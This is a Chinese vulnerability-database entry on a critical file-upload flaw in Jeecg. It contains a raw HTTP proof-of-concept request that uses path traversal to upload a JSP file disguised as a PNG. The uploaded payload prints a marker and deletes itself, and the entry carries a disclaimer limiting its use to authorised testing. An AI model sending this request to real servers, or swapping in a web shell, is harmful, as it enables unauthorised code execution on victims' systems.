---
title: Jeecg 存在文件上传漏洞
cve: ''
severity: 严重
type: 文件上传
vendor: jeecg
product: Jeecg
published: '2024-10-09'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/c629991e-2f4f-4953-9d5c-f9526f951d3e
biupoc_url: https://poc.biu.life/ti/WGCjT7t7YRD1B9j1-fHGF7ApZi2gs5EoABjyfVTdtqEHcnAfovgbmEL0Ec3q2qdZuA15XCJGz6XA
references: []
---

# Jeecg 存在文件上传漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/WGCjT7t7YRD1B9j1-fHGF7ApZi2gs5EoABjyfVTdtqEHcnAfovgbmEL0Ec3q2qdZuA15XCJGz6XA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：文件上传
- **影响产品**：Jeecg
- **收录日期**：2024-10-09
- **PoC 状态**：Public

## 描述

文件上传漏洞发生在应用程序允许用户上传文件的功能中，如果上传功能未能正确地验证和限制上传文件的类型和内容，攻击者可能利用此漏洞上传恶意文件，如包含可执行代码的脚本文件，从而在服务器上执行任意命令，控制或破坏系统。

## PoC

```http
POST /api/../commonController.do?parserXml HTTP/1.1
Host: x.x.x.x
Accept-Encoding: gzip, deflate
Content-Length: 463
User-Agent: Mozilla/2.0 (compatible; MSIE 3.01; Windows 95
Content-Type: multipart/form-data; boundary=----WebKitFormBoundarygcflwtei
Connection: close

------WebKitFormBoundarygcflwtei
Content-Disposition: form-data; "name="name"

zW9YCa.png
------WebKitFormBoundarygcflwtei
ontent-Disposition: form-data; name="documentTitle"

blank
------WebKitFormBoundarygcflwtei
Content-Disposition: form-data; name="file"; filename="zW9YCa.jsp"
Content-Type: image/png

<% out.println("HelloWorld");new java.io.File(application.getRealPath(request.getServletPath())).delete();%>
------WebKitFormBoundarygcflwtei--
```

独立文件：[`pocs/2024/2024_jeecg-存在文件上传漏洞.http`](../../pocs/2024/2024_jeecg-存在文件上传漏洞.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/c629991e-2f4f-4953-9d5c-f9526f951d3e
- 无
